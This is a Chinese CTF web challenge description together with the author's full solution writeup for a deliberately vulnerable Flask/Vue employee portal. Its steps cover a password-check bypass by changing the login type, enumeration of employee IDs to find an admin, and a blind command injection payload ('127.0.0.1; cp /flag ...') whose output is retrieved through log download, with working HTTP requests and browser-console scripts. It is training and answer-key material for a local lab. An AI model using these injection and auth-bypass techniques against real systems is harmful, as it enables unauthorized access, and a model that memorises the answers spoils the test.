* **题目名称：** JS来了

* **题目类型：** WEB

* **题目难度：** 中等

* **出题人：** 待确认

* **考点：**

1. 前端 JavaScript 代码审计（登录信封、AES 加密、`qaLogon` 逻辑）
2. 登录逻辑缺陷：`TEST_NIL_PASSWORD_LOGON` 让开启 SSO 的账号跳过密码校验
3. 通讯录工号枚举 + 角色越权，拿到管理员 Token
4. 无回显命令注入 + 日志下载外带读取 `/flag`

* **描述：**

important step of Penetration Testing

* **flag：** 默认静态 `flag{p0rtal_ss0_byp4ss_rce_l0g_l34k}`（构建参数 `FLAG` 可覆盖）。

* **预期解：**

1. 审计 `static/js/api.js`，发现正常登录类型为 `STANDARD_PASSWORD_LOGON`，另有测试用的 `TEST_NIL_PASSWORD_LOGON`；把登录信封的 `type` 改成后者即可免密登录 `admin`（角色仅为 `user`）。
2. 用 `admin` 的 Token 请求 `/api/contacts` 拿到全部工号，对每个工号发送免密登录请求，返回 200 的账号中 `marcus.reed` 的角色为 `admin`。
3. 用 `marcus.reed` 的 Token 调用 `/api/admin/ntp/sync`，`server` 参数存在无回显命令注入。
4. 注入 `127.0.0.1; cp /flag /var/log/portal/flag.txt`，再通过 `/api/admin/logs/download?name=flag.txt` 下载日志目录中的 Flag。

完整攻击链与 Burp 调试步骤见下方 Writeup。

* **附件：** `player/js-portal.zip`

---

## Writeup

题目描述：important step of Penetration Testing

### 一、题目信息

- 入口：`http://<host>:18080`
- 目标：读取服务器 `/flag`
- 默认 Flag：`flag{p0rtal_ss0_byp4ss_rce_l0g_l34k}`
- 技术栈：Flask + SQLite + Vue 3（本地 vendored，无构建步骤）
- 容器：单容器，Web 进程以非 root 用户 `ctf` 运行

### 二、攻击链（出题人视角）

1. **免密登录**：前端 `static/js/api.js` 中存在 `qaLogon` 逻辑。登录信封除
   `user`、`password`、`type` 外，还加入了 `client_id`、`device_id`、
   `request_id`、`timestamp`、`nonce`、`remember`、`locale`、`channel`
   等冗余字段，服务端只校验前三个字段。
   正常登录 `type` 为 `STANDARD_PASSWORD_LOGON`；把 `type` 改为
   `TEST_NIL_PASSWORD_LOGON`，即可让开启了 `sso_enabled` 的账号跳过密码校验。
   测试账号 `admin` 开启了该开关，登录后角色仅为 `user`。
2. **通讯录横向枚举**：`admin` 可读取 30 个用户的通讯录（含全部工号）。
   用脚本对每个工号发送 `TEST_NIL_PASSWORD_LOGON` 登录请求，只有 4 个账号
   返回 200：`admin`、`liam.bennett`、`nora.patel`、`marcus.reed`。其中 `marcus.reed` 的
   角色是 `admin`。
3. **进入管理后台**：前端路由守卫按 `role` 放行 `/admin`，后端所有
   `/api/admin/*` 接口也会校验角色；测试账号直接访问会得到 403。
4. **无回显命令注入**：管理后台的 NTP 同步把 `server` 直接拼进 shell，
   接口只返回“同步任务已提交”，不回显命令输出。
5. **日志下载外带**：后台日志下载只能读 `/var/log/portal/`。注入
   `127.0.0.1; cp /flag /var/log/portal/flag.txt`，刷新日志列表后下载
   `flag.txt` 即可拿到 Flag。

### 三、目录结构

```
.
├── Dockerfile
├── docker-compose.yml
├── requirements.txt
├── app.py                 # Flask 后端、鉴权、AES 解密、公告/会议室/设置、NTP 注入点
├── init_db.py             # 30 个用户种子数据（构建时执行）
├── bin/ntp-sync           # NTP 同步占位脚本
├── seed/logs/             # 初始系统日志
├── static/
│   ├── index.html
│   ├── css/style.css
│   ├── js/crypto.js       # AES-128-CBC Key/IV
│   ├── js/api.js          # 登录信封、冗余字段、qaLogon
│   ├── js/app.js          # Vue3 SPA、路由守卫、公告/会议室/后台页面
│   └── vendor/            # Vue3 / Vue Router / CryptoJS
└── README.md              # 题目信息 + 完整 Writeup
```

### 四、部署

#### 方式 A：Docker Compose（推荐）

```powershell
docker compose up -d --build
```

访问 <http://127.0.0.1:18080>。

#### 方式 B：Docker CLI

```powershell
docker build -t portal-ctf .
docker run -d --name portal-ctf -p 18080:8000 portal-ctf
```

查看状态：

```powershell
docker ps --filter name=portal-ctf
docker logs -f portal-ctf
```

停止/删除：

```powershell
docker rm -f portal-ctf
```

#### 抓包调试（Burp Suite）

题目在宿主端口 `18080`，Burp 监听保持默认 `8080`，两者不冲突。

1. Burp：`Proxy -> Proxy settings` 确认 listener 为 `127.0.0.1:8080`。
2. 浏览器任选：
   - 最省事：Burp `Proxy -> Intercept -> Open browser`，打开 `http://127.0.0.1:18080`。
   - Chrome/Edge：启动参数加 `--proxy-server=127.0.0.1:8080 "--proxy-bypass-list=<-loopback>"`；
     否则浏览器默认绕过 localhost，Burp 抓不到。
   - Firefox：手动代理 HTTP `127.0.0.1:8080`，取消“localhost 不使用代理”。
3. 打开 `http://127.0.0.1:18080`，输入 `admin` + 任意密码，点击登录。
4. Burp 开启 `Proxy -> Intercept`，抓到 `POST /api/auth/login`，把
   `"type":"STANDARD_PASSWORD_LOGON"` 改为 `"type":"TEST_NIL_PASSWORD_LOGON"`，
   点 Forward。
5. **Forward 请求后，Burp 很可能继续拦截响应**，需要在 Intercept 里再点一次
   Forward，或者直接关掉响应拦截，否则浏览器会一直转圈。
6. 返回 200 后浏览器会写入 `sessionStorage` 并进入通讯录。返回 403 时检查
   用户名是否为 `admin`；返回 400 时检查 JSON 是否被改坏。
7. 枚举可在登录后的 DevTools Console 执行：

```js
(async () => {
  const { contacts } = await PortalAPI.contacts();
  for (const c of contacts) {
    try {
      const d = await PortalAPI.qaLogon(c.username);
      console.log("OK", c.username, d.user.role);
    } catch (e) {
      console.log("NO", c.username, e.status || e.message);
    }
  }
})();
```

8. 拿到管理员 token 后进入后台：

```js
(async () => {
  const d = await PortalAPI.qaLogon("marcus.reed");
  PortalSession.setSession(d.token, d.user);
  location.hash = "#/admin/ntp";
})();
```

> 题目是 HTTP，不需要安装 Burp CA 证书；如果浏览器自动跳 HTTPS，手动改回 `http://`。
> 如果要在 Repeater 里改 `user`，先在 Console 用 `PortalCrypto.encrypt("marcus.reed")`
> 生成密文再替换。

### 五、修改 Flag

构建时传入：

```powershell
docker build --build-arg "FLAG=flag{your_real_flag}" -t portal-ctf .
docker rm -f portal-ctf
docker run -d --name portal-ctf -p 18080:8000 portal-ctf
```

或修改 `docker-compose.yml` 中 `build.args.FLAG` 后重新 `docker compose up -d --build`。

> Flag 在构建阶段写入镜像层。若比赛需要防止选手通过镜像历史获取，可在下发前
> 用运行时挂载或 `--mount=type=secret` 替代 `ARG`。

### 六、预期解（剧透）

#### 1. 找免密关键字

打开登录页，输入 `admin` / 任意密码，抓包可看到较大的登录信封。前端 JS 中
搜索 `TEST_NIL_PASSWORD_LOGON` 或 `qaLogon`，可看到 `api.js` 中的测试登录逻辑：

```js
var LOGON_TYPE = {
  STANDARD: "STANDARD_PASSWORD_LOGON",
  TEST_NIL: "TEST_NIL_PASSWORD_LOGON"
};
```

#### 2. 加密

`static/js/crypto.js` 中：

```js
AES_KEY = "P0rtal@2025Key!!"
AES_IV  = "2025@PortalIV16!"
```

AES-128-CBC + PKCS7 + Base64。可在浏览器控制台调用
`PortalCrypto.encrypt("admin")`，也可用 Python 复现：

```python
AES.new(b"P0rtal@2025Key!!", AES.MODE_CBC, b"2025@PortalIV16!")
```

#### 3. 免密登录测试账号

把信封改为（冗余字段可以保留，服务端不看）：

```json
{
  "user": "<AES('admin')>",
  "password": "<AES('任意值')>",
  "type": "TEST_NIL_PASSWORD_LOGON",
  "client_id": "js-portal-web",
  "device_id": "dev-xxxx",
  "request_id": "req-xxxx",
  "timestamp": 1762500000000,
  "nonce": "xxxx",
  "remember": false,
  "locale": "zh-CN",
  "channel": "web"
}
```

即可拿到 `admin` 的 token，角色为 `user`。

#### 4. 枚举管理员

用 `admin` token 请求 `/api/contacts` 拿到 30 个工号，对每个工号发送
`type:"TEST_NIL_PASSWORD_LOGON"` 登录请求。返回 200 的账号即开启了免密，
检查响应中的 `user.role`，`marcus.reed` 为 `admin`。

#### 5. 命令注入 + 日志外带

用 `marcus.reed` 的 token 调用：

```http
POST /api/admin/ntp/sync
Authorization: Bearer <admin_token>
Content-Type: application/json

{"server":"127.0.0.1; cp /flag /var/log/portal/flag.txt"}
```

接口返回“同步任务已提交”，无命令输出。随后：

```http
GET /api/admin/logs
GET /api/admin/logs/download?name=flag.txt
```

下载 `flag.txt` 得到 Flag。

### 七、设计说明

- **测试账号无后台权限**：`admin` 的 `role` 为 `user`，前端不显示“管理后台”
  入口，后端 `/api/admin/*` 全部返回 403。
- **路由守卫**：Vue Router `beforeEach` 校验 token 与 `role`；未登录访问
  `#/contacts` 会跳登录，非管理员访问 `#/admin` 会跳回通讯录。
- **通讯录不泄露角色**：`/api/contacts` 只返回姓名、工号、部门、职位、手机、
  邮箱，不返回 `role` 与 `sso_enabled`，必须枚举后才能确定管理员。
- **信封冗余字段**：`client_id`、`device_id`、`request_id`、`timestamp`、
  `nonce`、`remember`、`locale`、`channel` 都不参与校验，只用来增加 JS
  分析量；改包时只改 `type` 即可。
- **专业 type 值**：正常登录是 `STANDARD_PASSWORD_LOGON`，测试免密是
  `TEST_NIL_PASSWORD_LOGON`，不是把 `NIL` 换成 `NEED` 这种一眼可替换的命名。
- **通讯录姓名与顺序**：全部改为英文名（如 Ethan Cole、Maya Chen、Marcus Reed），
  真正的管理员 `marcus.reed` 放在列表第 16 位，不在首位；需要枚举完整列表
  才能找到，避免一眼就看到管理员。
- **陪衬功能**：普通用户侧有“通知公告”“会议室预订”，管理员侧有
  “系统设置”，均与攻击链无关，用来充实系统界面和接口面。
- **无回显注入**：NTP 接口丢弃 stdout/stderr，只返回任务已提交；必须用日志
  下载功能外带。
- **文件权限**：`/flag` 为 `root:ctf 640`，Web 用户 `ctf` 可读；日志目录
  `/var/log/portal` 归 `ctf` 所有，注入可写；Web 根目录归 `root`，不可写。
- **日志下载防穿越**：下载接口先取 `basename`，只读 `/var/log/portal/` 下的
  文件，不能直接下载 `/flag`。

### 八、注意事项

- `README.md` 含完整答案，比赛下发时只给题面。
- 默认 `JWT_SECRET` 仅用于本地/比赛环境，生产环境请替换。
- 如需增加难度，可在 NTP 接口加关键字过滤或登录限速；当前按“无提示、但
  链路可解”设计。
